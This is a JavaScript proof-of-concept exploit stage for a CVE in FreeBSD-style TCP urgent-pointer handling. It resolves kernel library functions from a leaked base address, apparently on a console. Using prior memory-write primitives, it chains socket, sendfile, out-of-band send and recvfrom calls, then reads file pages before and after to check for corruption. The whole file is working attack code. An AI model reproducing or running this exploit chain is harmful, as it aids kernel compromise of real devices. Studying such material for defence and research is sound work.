// CVE-2026-127748, following the FreeBSD regression test:
// big sendfile queued, small receive window, urgent byte while data is in
// flight, then drain the receiver so tcp_input processes the wrapped urp.
const SF_SIZE = 131073; // 0x20001

function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const fill = (p, n, seed) => { for (let i = 0; i < n; i++) write8(p + i, (i + seed) & 0xff); };
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };

  const b0 = malloc(0x1000), a0 = malloc(0x1000);
  const b1 = malloc(0x1000), a1 = malloc(0x1000);
  const b2 = malloc(0x1000), a2 = malloc(0x1000);
  const drain = malloc(0x4000);
  const saBind = malloc(16);
  write8(saBind + 0, 16); write8(saBind + 1, 2); write8(saBind + 2, 0); write8(saBind + 3, 0);
  write32(saBind + 4, 0x0100007f);
  const saOut = malloc(16); for (let i = 0; i < 16; i++) write8(saOut + i, 0);
  const salen = malloc(4); write32(salen, 16);
  const oob = malloc(1); write8(oob, 0x41);
  const sbytes = malloc(8); write32(sbytes, 0); write32(sbytes + 4, 0);
  const sndbuf = malloc(4); write32(sndbuf, SF_SIZE + 0x10000);
  const rcvbuf = malloc(4); write32(rcvbuf, 0x10000);

  const socket = S(0x1bb10), bind = S(0x1d210), listen = S(0x1b710), getsockname = S(0x1d3f0);
  const connect = S(0x1cbe0), accept = S(0x1b430), close = S(0x1c500);
  const setsockopt = S(0x1c420), open = S(0x1bed0), read = S(0x1b8d0), lseek = S(0x1cf50);
  const sendto = S(0x1d970), sendfile = S(0x1da50), recvfrom = S(0x1cd70);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'b0', addr: b0, length: 64 }, { tag: 'a0', addr: a0, length: 64 },
    { tag: 'b1', addr: b1, length: 64 }, { tag: 'a1', addr: a1, length: 64 },
    { tag: 'b2', addr: b2, length: 64 }, { tag: 'a2', addr: a2, length: 64 },
    { tag: 'sbytes', addr: sbytes, length: 8 },
  ];

  const calls = [
    { address: socket, args: [2, 1, 0], tag: 'socket_srv' },
    { address: bind, args: [5, saBind, 16], tag: 'bind0' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: getsockname, args: [5, saOut, salen], tag: 'getsockname' },
    { address: socket, args: [2, 1, 0], tag: 'socket_cli' },
    { address: connect, args: [8, saOut, 16], tag: 'connect' },
    { address: accept, args: [5, 0, 0], tag: 'accept' },
    { address: open, args: [str('/RY4BD8rpuW/common/font/SST-Roman.otf'), 0, 0], tag: 'f_font' },
    { address: setsockopt, args: [8, 0xffff, 0x1001, sndbuf, 4], tag: 'sndbuf' },
    { address: setsockopt, args: [9, 0xffff, 0x1002, rcvbuf, 4], tag: 'rcvbuf' },
    { address: lseek, args: [10, 0, 0], tag: 'l0' },
    { address: read, args: [10, b0, 0x1000], tag: 'rb0' },
    { address: lseek, args: [10, 0x10000, 0], tag: 'l1' },
    { address: read, args: [10, b1, 0x1000], tag: 'rb1' },
    { address: lseek, args: [10, 0x20000, 0], tag: 'l2' },
    { address: read, args: [10, b2, 0x1000], tag: 'rb2' },
    { address: sendfile, args: [10, 8, 0, SF_SIZE, 0, sbytes], stack_args: [0], tag: 'sendfile' },
    { address: sendto, args: [8, oob, 1, 1, 0, 0], tag: 'send_oob' },
    { address: close, args: [8], tag: 'close_cli' },
  ];
  for (let i = 0; i < 9; i++)
    calls.push({ address: recvfrom, args: [9, drain, 0x4000, 0, 0, 0], tag: 'drain' + i });
  calls.push(
    { address: lseek, args: [10, 0, 0], tag: 'l0b' },
    { address: read, args: [10, a0, 0x1000], tag: 'ra0' },
    { address: lseek, args: [10, 0x10000, 0], tag: 'l1b' },
    { address: read, args: [10, a1, 0x1000], tag: 'ra1' },
    { address: lseek, args: [10, 0x20000, 0], tag: 'l2b' },
    { address: read, args: [10, a2, 0x1000], tag: 'ra2' },
  );
  return calls;
}
